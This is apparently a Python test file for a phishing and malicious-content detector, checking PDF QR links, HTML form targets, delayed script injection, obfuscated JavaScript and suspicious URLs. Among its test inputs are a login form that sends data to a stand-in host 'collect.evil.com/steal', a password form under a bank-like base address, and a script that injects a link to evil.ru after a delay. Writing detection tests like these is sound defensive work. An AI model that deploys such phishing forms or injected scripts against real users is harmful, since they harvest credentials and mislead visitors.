from pathlib import Path

from backend.url_rules import url_verdict
from core.pipeline import analyze_object
from parsers.html_parser import parse_html
from parsers.pdf_parser import parse_pdf
from parsers.url_parser import parse_url

FIXTURES = Path(__file__).resolve().parent / "fixtures"


def test_qr_embedded_url_in_pdf_is_flagged() -> None:
    data = (FIXTURES / "qr_doc.pdf").read_bytes()

    result = analyze_object(data, "qr_doc.pdf")

    # Один QR-URL — подозрение, но не подтверждённый фишинг.
    assert result.verdict == "suspicious"
    assert "QR_EMBEDDED_URL" in [r.code for r in result.reasons]


def test_base_href_page_is_not_cross_domain() -> None:
    html = (
        '<base href="https://bank-secure.ru/">'
        '<form action="/login" method="POST">'
        '<input type="password" name="pw">'
        "</form>"
    )

    f = parse_html(html, base_url="http://test-local-site.com/")

    assert f.cross_domain_action is False
    assert f.password_capture is True


def test_action_to_foreign_host_still_cross_domain() -> None:
    html = '<form action="https://collect.evil.com/steal" method="POST">'

    f = parse_html(html, base_url="http://test-local-site.com/")

    assert f.cross_domain_action is True


def test_deferred_dom_scripts_flagged() -> None:
    html = (
        "<script>setTimeout(function(){"
        "document.body.innerHTML += '<a href=https://evil.ru/dyn>go</a>';"
        "}, 50);</script>"
    )

    result = analyze_object(html.encode(), "page.html", "http://test-local-site.com/")

    assert "SUSPICIOUS_JS" in [r.code for r in result.reasons]


def test_obfuscated_js_file_verdict() -> None:
    data = (FIXTURES / "obfuscated.js").read_bytes()

    result = analyze_object(data, "obfuscated.js")

    assert result.type == "js"
    assert result.verdict == "suspicious"


def test_url_rules_beheaviour() -> None:
    rules = url_verdict("http://192.168.1.5/login")
    assert rules == {
        "verdict": "suspect",
        "reason": "ip_instead_of_domain",
        "confidence": 0.8,
    }
    assert url_verdict("https://sberbank.ru") is None
    features = parse_url("https://user:pw@bit.ly/a")
    assert features.has_credentials and features.shortener == "bit.ly"
